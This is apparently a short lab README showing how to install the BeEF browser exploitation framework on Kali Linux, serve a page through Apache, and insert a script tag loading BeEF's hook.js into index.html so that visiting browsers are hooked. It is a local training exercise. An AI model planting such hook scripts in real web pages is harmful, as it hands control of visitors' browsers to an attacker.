Install Beef-Xss Using apt 
> sudo apt update
> sudo apt install beef-xss

##Install apache2 
> sudo apt install apache2

##Add script to index.html
> cd /var/www/html/
> <script src="http://127.0.0.1:3000/hook.js"></script>

##Start beEF and run apache
> beef-xss
> systemctl enable apache2
> systemctl start apache2
> systemctl status apache2

Results
<img width="1366" height="705" alt="appache 2 running" src="https://github.com/user-attachments/assets/fa436d4c-96b5-4e31-8a50-ebb6e2017992" />
<img width="1366" height="705" alt="kail linux  - VMware Workstation 17 Player  22_21_20" src="https://github.com/user-attachments/assets/23deae6e-e19e-492e-8878-9869fe9ceb97" />
<img width="1366" height="705" alt="kail linux  - VMware Workstation 17 Player  22_23_05" src="https://github.com/user-attachments/assets/e1a32464-f093-436c-8997-2d1b4299e81f" />
<img width="1600" height="708" alt="beef -xss " src="https://github.com/user-attachments/assets/3842b8c6-e141-49da-adb4-538f1581c728" />


